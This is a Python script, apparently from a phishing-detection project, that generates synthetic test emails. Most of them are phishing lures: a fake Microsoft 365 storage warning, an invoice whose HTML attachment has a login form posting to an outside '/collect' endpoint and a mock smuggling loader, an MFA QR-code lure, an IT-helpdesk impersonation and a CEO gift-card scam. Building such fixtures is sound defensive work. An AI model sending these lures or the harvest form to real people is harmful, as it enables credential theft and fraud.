# ruff: noqa: E501  (email content: header values and HTML lines are kept verbatim)
"""Generate the showcase emails in ``samples/`` (synthetic, inert, sanitized).

    python scripts/make_samples.py           # (re)write samples/*.eml
    python scripts/make_samples.py --check   # exit 1 if a committed sample is out of date

Every sample is synthetic. Rules (docs/dev-log/PLAN.md §2, NEXT_STEP.md Phase 6 §1):
- recipients are ``victim@example.com`` (Example Corp); other parties use RFC 2606 names,
  documentation IPs (192.0.2/24, 198.51.100/24, 203.0.113/24) or invented lookalike domains;
- scripts in attachments only *mimic* HTML-smuggling patterns: the "payload" is a plain
  sentence and nothing is ever written, clicked or submitted;
- the QR code is generated here (``qrcode``, dev dependency) and encodes an invented URL;
- output is deterministic (fixed dates, boundaries and Message-IDs) so ``--check`` works.
Needs the ``qrcode`` package (``pip install -e ".[dev]"``).
"""

from __future__ import annotations

import argparse
import base64
import struct
import sys
import zlib
from pathlib import Path

OUT = Path(__file__).resolve().parents[1] / "samples"
NL = "\n"


def b64(data: bytes) -> str:
    raw = base64.b64encode(data).decode("ascii")
    return NL.join(raw[i : i + 76] for i in range(0, len(raw), 76))


def headers(pairs: list[tuple[str, str]]) -> str:
    return NL.join(f"{k}: {v}" for k, v in pairs)


def received(hops: list[str]) -> list[tuple[str, str]]:
    return [("Received", h) for h in hops]


def alternative(boundary: str, text: str, html: str) -> str:
    return (
        f"--{boundary}{NL}Content-Type: text/plain; charset=utf-8{NL}"
        f"Content-Transfer-Encoding: 8bit{NL}{NL}{text.strip()}{NL}{NL}"
        f"--{boundary}{NL}Content-Type: text/html; charset=utf-8{NL}"
        f"Content-Transfer-Encoding: 8bit{NL}{NL}{html.strip()}{NL}{NL}--{boundary}--{NL}"
    )


def page(title: str, body: str, accent: str = "#0f6cbd") -> str:
    return f"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>{title}</title></head>
<body style="margin:0;background:#f3f4f6;font-family:Segoe UI,Arial,sans-serif;color:#1f2937">
<table role="presentation" width="100%" cellpadding="0" cellspacing="0"><tr><td align="center">
<table role="presentation" width="600" cellpadding="0" cellspacing="0" style="background:#ffffff;margin:24px 0;border-top:4px solid {accent}">
<tr><td style="padding:28px 32px;font-size:15px;line-height:1.55">
{body}
</td></tr></table></td></tr></table>
</body></html>"""


# --------------------------------------------------------------------------- 01


def sample_01() -> str:
    lure = "https://outlook-office365.mailbox-quota-micr0soft.com/owa/storage/upgrade?tenant=example.com&uid=7f3a9c"
    text = f"""
Microsoft 365

Your mailbox victim@example.com is almost full (49.6 GB of 50 GB).

Incoming messages are being held and will be deleted after 24 hours. To keep receiving
email, verify your account and claim the free storage upgrade for Example Corp users.

Upgrade storage: {lure}

If you do not complete this within 24 hours your mailbox will be suspended.

Microsoft 365 Message Center
"""
    html = page(
        "Mailbox storage",
        f"""<p style="font-size:20px;font-weight:600;margin:0 0 16px">Microsoft 365</p>
<p>Your mailbox <b>victim@example.com</b> is almost full.</p>
<table role="presentation" width="100%" style="background:#f3f4f6;margin:12px 0"><tr>
<td style="padding:10px"><div style="background:#d13438;width:99%;height:10px"></div>
<div style="font-size:13px;margin-top:6px">49.6 GB of 50 GB used</div></td></tr></table>
<p>Incoming messages are being held and will be deleted after 24 hours. To keep receiving
email, verify your account and claim the free storage upgrade for Example Corp users.</p>
<p style="margin:24px 0"><a href="{lure}" style="background:#0f6cbd;color:#fff;padding:10px 22px;text-decoration:none">https://outlook.office365.com/storage</a></p>
<p style="font-size:13px;color:#6b7280">If you do not complete this within 24 hours your
mailbox will be suspended. &copy; Microsoft Corporation</p>""",
    )
    hdr = headers(
        [
            ("Return-Path", "<bounce-7f3a9c@mx-relay.quota-notify.example.net>"),
            *received(
                [
                    "from mx-relay.quota-notify.example.net (mx-relay.quota-notify.example.net"
                    " [203.0.113.45]) by mx1.example.com (Postfix) with ESMTPS id 4XyZ1"
                    " for <victim@example.com>; Tue, 18 Nov 2025 06:42:19 +0000",
                    "from localhost (unknown [198.51.100.23]) by mx-relay.quota-notify.example.net"
                    " (Postfix) with ESMTP id 9B2C1; Tue, 18 Nov 2025 06:42:17 +0000",
                ]
            ),
            (
                "Authentication-Results",
                "mx1.example.com; spf=fail (sender IP is 203.0.113.45)"
                " smtp.mailfrom=quota-notify.example.net; dkim=none (message not signed);"
                " dmarc=fail action=quarantine header.from=micr0soft-365.com",
            ),
            ("From", '"Microsoft 365" <no-reply@micr0soft-365.com>'),
            ("To", "victim@example.com"),
            ("Subject", "Action required: your mailbox storage is full"),
            ("Date", "Tue, 18 Nov 2025 06:42:15 +0000"),
            ("Message-ID", "<20251118064215.7f3a9c@micr0soft-365.com>"),
            ("MIME-Version", "1.0"),
            ("Content-Type", 'multipart/alternative; boundary="b01-alt"'),
        ]
    )
    return f"{hdr}{NL}{NL}{alternative('b01-alt', text, html)}"


# --------------------------------------------------------------------------- 02

SMUGGLING_HTML = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Invoice INV-2025-0417</title></head>
<body style="font-family:Arial,sans-serif;background:#eef2f7">
<!-- PhishLens SAMPLE (inert). Mimics HTML-smuggling + credential-harvest patterns only.
     The "payload" is a plain sentence; nothing is written, clicked or submitted. -->
<div style="max-width:420px;margin:60px auto;background:#fff;padding:28px">
<h2>Secure document viewer</h2>
<p>Sign in with your work account to view <b>INV-2025-0417.pdf</b>.</p>
<form action="https://docs-viewer-secure.workers.dev/collect" method="post">
<input type="email" name="login" placeholder="name@example.com"><br>
<input type="password" name="passwd" placeholder="Password"><br>
<button type="submit">View document</button>
</form>
</div>
<script>
// Inert imitation of a smuggling loader: decodes a harmless sentence, never saves it.
var data = atob("UGhpc2hMZW5zIHNhbXBsZTogaW5lcnQgc3RyaW5nLCBub3QgYSBwYXlsb2FkLg==");
var blob = new Blob([data], {type: "application/octet-stream"});
var link = document.createElement("a");
link.href = URL.createObjectURL(blob);
link.download = "INV-2025-0417.iso";
// The link is never activated: nothing is downloaded.
</script>
</body></html>
"""


def sample_02() -> str:
    text = """
Hello,

Please find attached invoice INV-2025-0417 for the October maintenance contract
(EUR 18,460.00). Payment is due within 7 days to avoid a late fee.

The invoice opens in our secure document viewer; sign in with your work account to view it.

Kind regards,
Laura Mendes
Accounts Receivable, Northwind Facility Services
"""
    html = page(
        "Invoice",
        """<p>Hello,</p>
<p>Please find attached invoice <b>INV-2025-0417</b> for the October maintenance contract
(<b>EUR&nbsp;18,460.00</b>). Payment is due within 7 days to avoid a late fee.</p>
<p>The invoice opens in our secure document viewer; sign in with your work account to view it.</p>
<p>Kind regards,<br>Laura Mendes<br><span style="color:#6b7280">Accounts Receivable,
Northwind Facility Services</span></p>""",
        accent="#2f855a",
    )
    hdr = headers(
        [
            ("Return-Path", "<billing@northwind-facility-services.com>"),
            *received(
                [
                    "from mail.northwind-facility-services.com (mail.northwind-facility-services.com"
                    " [198.51.100.77]) by mx1.example.com (Postfix) with ESMTPS id 7KQ2"
                    " for <victim@example.com>; Wed, 05 Nov 2025 09:14:03 +0000",
                ]
            ),
            (
                "Authentication-Results",
                "mx1.example.com; spf=pass smtp.mailfrom=northwind-facility-services.com;"
                " dkim=pass header.d=northwind-facility-services.com header.s=s1;"
                " dmarc=pass header.from=northwind-facility-services.com",
            ),
            (
                "DKIM-Signature",
                "v=1; a=rsa-sha256; d=northwind-facility-services.com; s=s1;"
                " h=from:to:subject:date; bh=SAMPLE; b=SAMPLE",
            ),  # fmt: skip
            ("From", '"Laura Mendes" <billing@northwind-facility-services.com>'),
            ("To", "victim@example.com"),
            ("Subject", "Invoice INV-2025-0417 - payment due"),
            ("Date", "Wed, 05 Nov 2025 09:14:01 +0000"),
            ("Message-ID", "<inv-2025-0417.b8e1@northwind-facility-services.com>"),
            ("MIME-Version", "1.0"),
            ("Content-Type", 'multipart/mixed; boundary="b02-mix"'),
        ]
    )
    body = (
        f'--b02-mix{NL}Content-Type: multipart/alternative; boundary="b02-alt"{NL}{NL}'
        f"{alternative('b02-alt', text, html)}{NL}"
        f'--b02-mix{NL}Content-Type: text/html; name="INV-2025-0417.html"{NL}'
        f'Content-Disposition: attachment; filename="INV-2025-0417.html"{NL}'
        f"Content-Transfer-Encoding: base64{NL}{NL}{b64(SMUGGLING_HTML.encode())}{NL}"
        f"--b02-mix--{NL}"
    )
    return f"{hdr}{NL}{NL}{body}"


# --------------------------------------------------------------------------- 03

QR_URL = "https://mfa-reenroll-example.pages.dev/m365/enroll?u=victim%40example.com"


def qr_png(data: str, box: int = 6, border: int = 2) -> bytes:
    """A 1-bit greyscale PNG of the QR code, byte-identical on every OS and library version.

    ``qrcode`` only builds the module matrix. The PNG is written here with *stored* (level 0)
    deflate blocks, because Pillow's compressed output depends on the zlib build it ships with
    (it differed between Windows and Linux wheels, which made ``--check`` fail in CI).
    """
    import qrcode

    qr = qrcode.QRCode(border=border)
    qr.add_data(data)
    qr.make(fit=True)
    matrix = qr.get_matrix()  # includes the border, True = dark module
    width = len(matrix) * box
    raw = bytearray()
    for row in matrix:
        bits = "".join(("0" if dark else "1") * box for dark in row)  # 0 = black
        bits += "0" * (-len(bits) % 8)
        line = b"\x00" + int(bits, 2).to_bytes(len(bits) // 8, "big")  # filter type 0
        raw += line * box

    def chunk(kind: bytes, payload: bytes) -> bytes:
        body = kind + payload
        return struct.pack(">I", len(payload)) + body + struct.pack(">I", zlib.crc32(body))

    header = struct.pack(">IIBBBBB", width, width, 1, 0, 0, 0, 0)
    return (
        b"\x89PNG\r\n\x1a\n"
        + chunk(b"IHDR", header)
        + chunk(b"IDAT", zlib.compress(bytes(raw), 0))
        + chunk(b"IEND", b"")
    )


def sample_03() -> str:
    text = """
Multi-factor authentication re-enrollment required

Example Corp is moving all accounts to the new Microsoft Authenticator policy.
Your current MFA registration for victim@example.com expires today.

Scan the QR code in this message with your phone camera to re-enroll.
Accounts that are not re-enrolled within 24 hours will be locked.

IT Security Team
"""
    html = page(
        "MFA re-enrollment",
        """<p style="font-size:19px;font-weight:600;margin:0 0 14px">MFA re-enrollment required</p>
<p>Example Corp is moving all accounts to the new Microsoft Authenticator policy. Your current
MFA registration for <b>victim@example.com</b> expires <b>today</b>.</p>
<p>Scan the QR code below with your phone camera to re-enroll.</p>
<p style="text-align:center"><img src="cid:mfa-qr@sample" width="180" height="180" alt="QR code"></p>
<p style="font-size:13px;color:#6b7280">Accounts that are not re-enrolled within 24 hours
will be locked. &mdash; IT Security Team</p>""",
        accent="#5c2d91",
    )
    hdr = headers(
        [
            ("Return-Path", "<notify@secure-identity-alerts.example.net>"),
            *received(
                [
                    "from smtp.secure-identity-alerts.example.net (smtp.secure-identity-alerts.example.net"
                    " [192.0.2.141]) by mx1.example.com (Postfix) with ESMTPS id 2QRA"
                    " for <victim@example.com>; Mon, 10 Nov 2025 07:58:44 +0000",
                ]
            ),
            (
                "Authentication-Results",
                "mx1.example.com; spf=softfail (domain does not designate 192.0.2.141)"
                " smtp.mailfrom=secure-identity-alerts.example.net; dkim=none;"
                " dmarc=fail header.from=secure-identity-alerts.example.net",
            ),
            ("From", '"Microsoft Authenticator" <notify@secure-identity-alerts.example.net>'),
            ("To", "victim@example.com"),
            ("Subject", "Urgent: MFA re-enrollment required for victim@example.com"),
            ("Date", "Mon, 10 Nov 2025 07:58:40 +0000"),
            ("Message-ID", "<mfa.reenroll.55c1@secure-identity-alerts.example.net>"),
            ("MIME-Version", "1.0"),
            ("Content-Type", 'multipart/related; boundary="b03-rel"'),
        ]
    )
    body = (
        f'--b03-rel{NL}Content-Type: multipart/alternative; boundary="b03-alt"{NL}{NL}'
        f"{alternative('b03-alt', text, html)}{NL}"
        f'--b03-rel{NL}Content-Type: image/png; name="enroll.png"{NL}'
        f'Content-Disposition: inline; filename="enroll.png"{NL}'
        f"Content-ID: <mfa-qr@sample>{NL}Content-Transfer-Encoding: base64{NL}{NL}"
        f"{b64(qr_png(QR_URL))}{NL}--b03-rel--{NL}"
    )
    return f"{hdr}{NL}{NL}{body}"


# --------------------------------------------------------------------------- 04


def sample_04() -> str:
    form = "https://docs.google.com/forms/d/e/1FAIpQLSc-SAMPLE-example-account-check/viewform"
    text = f"""
Hi,

We are migrating Example Corp mailboxes to the new mail server this weekend. To avoid losing
access, please confirm your account details using the IT verification form below by end of day:

{form}

If you have any issues reply to this email and our helpdesk will help you.

Thanks,
IT Helpdesk
Example Corp
"""
    html = page(
        "Mailbox migration",
        f"""<p>Hi,</p>
<p>We are migrating Example Corp mailboxes to the new mail server this weekend. To avoid
losing access, please confirm your account details using the IT verification form below
by <b>end of day</b>:</p>
<p><a href="{form}">IT account verification form</a></p>
<p>If you have any issues reply to this email and our helpdesk will help you.</p>
<p>Thanks,<br>IT Helpdesk<br>Example Corp</p>""",
        accent="#374151",
    )
    hdr = headers(
        [
            ("Return-Path", "<examplecorp.it.helpdesk@gmail.com>"),
            *received(
                [
                    "from mail-sor-f41.google.com (mail-sor-f41.google.com [198.51.100.41]) by"
                    " mx1.example.com (Postfix) with ESMTPS id 5HDK for <victim@example.com>;"
                    " Thu, 13 Nov 2025 15:21:09 +0000",
                    "by mail-sor-f41.google.com with SMTP id a1sample for <victim@example.com>;"
                    " Thu, 13 Nov 2025 07:21:08 -0800 (PST)",
                ]
            ),
            ("ARC-Seal", "i=1; a=rsa-sha256; d=example.com; s=arc; cv=none; b=SAMPLE"),
            (
                "ARC-Authentication-Results",
                "i=1; mx1.example.com; spf=pass smtp.mailfrom=gmail.com;"
                " dkim=pass header.d=gmail.com; dmarc=pass header.from=gmail.com",
            ),
            (
                "Authentication-Results",
                "mx1.example.com; spf=pass smtp.mailfrom=gmail.com;"
                " dkim=pass header.d=gmail.com header.s=20230601; dmarc=pass header.from=gmail.com",
            ),
            ("From", '"IT Helpdesk example.com" <examplecorp.it.helpdesk@gmail.com>'),
            ("Reply-To", "examplecorp-servicedesk@outlook.com"),
            ("To", "victim@example.com"),
            ("Subject", "Mailbox migration - confirm your account today"),
            ("Date", "Thu, 13 Nov 2025 07:21:08 -0800"),
            ("Message-ID", "<CAsample04.migration@mail.gmail.com>"),
            ("MIME-Version", "1.0"),
            ("Content-Type", 'multipart/alternative; boundary="b04-alt"'),
        ]
    )
    return f"{hdr}{NL}{NL}{alternative('b04-alt', text, html)}"


# --------------------------------------------------------------------------- 05


def sample_05() -> str:
    text = """
Hi,

Are you at your desk? I need you to handle something for me urgently and confidentially.

I am in a board meeting and can't take calls. We need 8 Apple gift cards ($200 each) for a
client appreciation event today. Please purchase them and send me the codes by email as soon
as possible. I will make sure you are reimbursed this afternoon.

Keep this between us for now, it's a surprise.

Daniel Reyes
Chief Executive Officer
Sent from my iPhone
"""
    html = page(
        "Quick favour",
        """<p>Hi,</p>
<p>Are you at your desk? I need you to handle something for me <b>urgently</b> and
confidentially.</p>
<p>I am in a board meeting and can't take calls. We need 8 Apple gift cards ($200 each) for a
client appreciation event today. Please purchase them and send me the codes by email as soon
as possible. I will make sure you are reimbursed this afternoon.</p>
<p>Keep this between us for now, it's a surprise.</p>
<p>Daniel Reyes<br>Chief Executive Officer<br><span style="color:#6b7280">Sent from my iPhone</span></p>""",
        accent="#6b7280",
    )
    hdr = headers(
        [
            ("Return-Path", "<daniel.reyes.office@gmail.com>"),
            *received(
                [
                    "from mail-sor-f69.google.com (mail-sor-f69.google.com [198.51.100.69]) by"
                    " mx1.example.com (Postfix) with ESMTPS id 8BEC for <victim@example.com>;"
                    " Fri, 21 Nov 2025 10:03:27 +0000",
                ]
            ),
            (
                "Authentication-Results",
                "mx1.example.com; spf=pass smtp.mailfrom=gmail.com;"
                " dkim=pass header.d=gmail.com header.s=20230601; dmarc=pass header.from=gmail.com",
            ),
            ("From", '"Daniel Reyes" <daniel.reyes.office@gmail.com>'),
            ("Reply-To", "d.reyes.ceo@outlook.com"),
            ("To", "victim@example.com"),
            ("Subject", "Urgent request - are you available?"),
            ("Date", "Fri, 21 Nov 2025 10:03:25 +0000"),
            ("Message-ID", "<CAsample05.favour@mail.gmail.com>"),
            ("MIME-Version", "1.0"),
            ("Content-Type", 'multipart/alternative; boundary="b05-alt"'),
        ]
    )
    return f"{hdr}{NL}{NL}{alternative('b05-alt', text, html)}"


# --------------------------------------------------------------------------- 06

ARTICLES = [
    ("Quarterly product roadmap: what ships in Q1", "roadmap-q1"),
    ("Customer story: scaling support with fewer tickets", "customer-story-support"),
    ("Five tips for safer remote work", "remote-work-tips"),
    ("Webinar: building accessible dashboards", "webinar-accessible-dashboards"),
    ("Release notes 4.12: faster search and new filters", "release-4-12"),
    ("Community spotlight: the November meetup", "community-november"),
    ("Engineering blog: how we cut build times in half", "build-times"),
    ("Ask the team: your questions about data export", "ask-data-export"),
    ("Pricing update for annual plans", "pricing-annual"),
    ("Event recap: Example Conf 2025", "example-conf-recap"),
    ("Security notice: improving account protection", "security-protection"),
    ("Help center: new getting-started guides", "help-getting-started"),
]


def tracked(n: int, target: str) -> str:
    return f"https://u4812.ct.sendgrid.net/ls/click?upn=SAMPLE{n:03d}-{target.replace('/', '-')}"


def sample_06() -> str:
    items_html: list[str] = []
    items_text: list[str] = []
    n = 0
    for title, slug in ARTICLES:
        n += 1
        read = tracked(n, f"news.example.org/{slug}")
        n += 1
        share = tracked(n, f"news.example.org/share/{slug}")
        items_html.append(
            f'<tr><td style="padding:12px 0;border-bottom:1px solid #e5e7eb">'
            f'<a href="{read}" style="font-size:16px;color:#0f6cbd;text-decoration:none">{title}</a><br>'
            f'<a href="{read}" style="font-size:13px">Read more</a> &middot; '
            f'<a href="{share}" style="font-size:13px">Share</a></td></tr>'
        )
        items_text.append(f"- {title}: https://news.example.org/{slug}")
    footer_links = [
        ("Manage preferences", "news.example.org/preferences"),
        ("Unsubscribe", "news.example.org/unsubscribe"),
        ("View in browser", "news.example.org/view/2025-11"),
        ("Privacy policy", "www.example.org/privacy"),
        ("Help center", "help.example.org/"),
        ("Contact us", "www.example.org/contact"),
        ("Blog", "blog.example.org/"),
        ("Careers", "www.example.org/careers"),
    ]
    footer = " &middot; ".join(
        f'<a href="{tracked(100 + i, t)}" style="color:#6b7280">{label}</a>'
        for i, (label, t) in enumerate(footer_links)
    )
    html = page(
        "Example Monthly - November 2025",
        f"""<p style="font-size:22px;font-weight:700;margin:0">Example Monthly</p>
<p style="color:#6b7280;margin:4px 0 18px">November 2025 &middot; news.example.org</p>
<p>Hi there, here is what happened at Example this month.</p>
<table role="presentation" width="100%">{"".join(items_html)}</table>
<p style="font-size:12px;color:#6b7280;margin-top:28px">You are receiving this because you
subscribed at example.org. Example Inc., 100 Example Street, Example City.<br>{footer}</p>""",
        accent="#0f6cbd",
    )
    text = (
        "Example Monthly - November 2025\n\nHi there, here is what happened at Example this month.\n\n"
        + "\n".join(items_text)
        + "\n\nManage preferences: https://news.example.org/preferences\n"
        "Unsubscribe: https://news.example.org/unsubscribe\n"
    )
    hdr = headers(
        [
            ("Return-Path", "<bounces+4812-sample=example.com@em4812.news.example.org>"),
            *received(
                [
                    "from o1.ptr4812.news.example.org (o1.ptr4812.news.example.org"
                    " [203.0.113.18]) by mx1.example.com (Postfix) with ESMTPS id 1NWS"
                    " for <victim@example.com>; Tue, 25 Nov 2025 14:00:06 +0000",
                    "by filter-send-4812 with SMTP id sample06; Tue, 25 Nov 2025 14:00:05 +0000",
                ]
            ),
            ("ARC-Seal", "i=1; a=rsa-sha256; d=example.com; s=arc; cv=none; b=SAMPLE"),
            (
                "ARC-Authentication-Results",
                "i=1; mx1.example.com; spf=pass smtp.mailfrom=em4812.news.example.org;"
                " dkim=pass header.d=news.example.org; dmarc=pass header.from=news.example.org",
            ),
            (
                "Authentication-Results",
                "mx1.example.com; spf=pass smtp.mailfrom=em4812.news.example.org;"
                " dkim=pass header.d=news.example.org header.s=s1;"
                " dmarc=pass header.from=news.example.org",
            ),
            ("From", '"Example Monthly" <newsletter@news.example.org>'),
            ("To", "victim@example.com"),
            ("Subject", "Example Monthly: Q1 roadmap, release 4.12 and more"),
            ("Date", "Tue, 25 Nov 2025 14:00:04 +0000"),
            ("Message-ID", "<newsletter-2025-11.4812@news.example.org>"),
            ("List-Unsubscribe", "<https://news.example.org/unsubscribe>"),
            ("List-Unsubscribe-Post", "List-Unsubscribe=One-Click"),
            ("MIME-Version", "1.0"),
            ("Content-Type", 'multipart/alternative; boundary="b06-alt"'),
        ]
    )
    return f"{hdr}{NL}{NL}{alternative('b06-alt', text, html)}"


# --------------------------------------------------------------------------- 07


def sample_07() -> str:
    reset = "https://github.com/password_reset/SAMPLEtoken0000000000000000000000"
    text = f"""
We heard that you lost your GitHub password. Sorry about that!

But don't worry! You can use the following link to reset your password:

{reset}

If you don't use this link within 3 hours, it will expire. To get a new password reset link,
visit https://github.com/password_reset

Thanks,
The GitHub Team
"""
    html = page(
        "Reset your password",
        f"""<p style="font-size:20px;font-weight:600;margin:0 0 14px">Reset your GitHub password</p>
<p>We heard that you lost your GitHub password. Sorry about that!</p>
<p>But don't worry! You can use the following button to reset your password:</p>
<p style="margin:22px 0"><a href="{reset}" style="background:#2da44e;color:#fff;padding:10px 20px;text-decoration:none">Reset your password</a></p>
<p style="font-size:13px;color:#6b7280">If you don't use this link within 3 hours, it will
expire. To get a new password reset link, visit
<a href="https://github.com/password_reset">https://github.com/password_reset</a>.</p>
<p>Thanks,<br>The GitHub Team</p>""",
        accent="#24292f",
    )
    hdr = headers(
        [
            ("Return-Path", "<noreply@github.com>"),
            *received(
                [
                    "from out-21.smtp.github.com (out-21.smtp.github.com [192.0.2.21]) by"
                    " mx1.example.com (Postfix) with ESMTPS id 3PWR for <victim@example.com>;"
                    " Sat, 22 Nov 2025 18:30:12 +0000",
                ]
            ),
            ("ARC-Seal", "i=1; a=rsa-sha256; d=example.com; s=arc; cv=none; b=SAMPLE"),
            (
                "ARC-Authentication-Results",
                "i=1; mx1.example.com; spf=pass smtp.mailfrom=github.com;"
                " dkim=pass header.d=github.com; dmarc=pass header.from=github.com",
            ),
            (
                "Authentication-Results",
                "mx1.example.com; spf=pass smtp.mailfrom=github.com;"
                " dkim=pass header.d=github.com header.s=pf2023; dmarc=pass header.from=github.com",
            ),
            ("From", '"GitHub" <noreply@github.com>'),
            ("To", "victim@example.com"),
            ("Subject", "[GitHub] Please reset your password"),
            ("Date", "Sat, 22 Nov 2025 18:30:10 +0000"),
            ("Message-ID", "<sample07.password_reset@github.com>"),
            ("MIME-Version", "1.0"),
            ("Content-Type", 'multipart/alternative; boundary="b07-alt"'),
        ]
    )
    return f"{hdr}{NL}{NL}{alternative('b07-alt', text, html)}"


SAMPLES = {
    "01_m365_credential_harvest.eml": sample_01,
    "02_invoice_html_smuggling.eml": sample_02,
    "03_quishing_mfa.eml": sample_03,
    "04_internal_it_impersonation.eml": sample_04,
    "05_ceo_gift_card_bec.eml": sample_05,
    "06_legit_newsletter.eml": sample_06,
    "07_legit_password_reset.eml": sample_07,
}


def main(argv: list[str]) -> int:
    parser = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    parser.add_argument("--check", action="store_true")
    args = parser.parse_args(argv)
    stale = []
    for name, build in SAMPLES.items():
        content = build().encode("utf-8")
        path = OUT / name
        if args.check:
            if not path.is_file() or path.read_bytes() != content:
                stale.append(name)
        else:
            path.write_bytes(content)
            print(f"wrote samples/{name}")
    if stale:
        print("out of date (run scripts/make_samples.py):", ", ".join(stale))
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
